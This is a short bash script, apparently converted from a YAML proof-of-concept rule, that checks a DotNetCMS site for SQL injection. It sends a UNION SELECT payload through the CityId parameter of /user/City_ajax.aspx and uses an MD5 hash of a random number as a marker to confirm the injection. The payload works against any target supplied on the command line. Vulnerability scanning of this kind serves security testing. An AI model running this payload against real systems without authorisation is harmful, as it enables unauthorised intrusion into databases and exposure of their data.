#!/bin/bash
# Converted from pocs\dotnetcms-sqli.yml

r1=$(( $RANDOM % (1000000000 - 800000000) + 800000000 ))
r2=$(( $RANDOM % (100 - 1) + 1 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/user/City_ajax.aspx"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe GET "$1/user/City_ajax.aspx?CityId=$r2'union%20select%20sys.fn_sqlvarbasetostr(HashBytes('MD5','$r1')),2--"
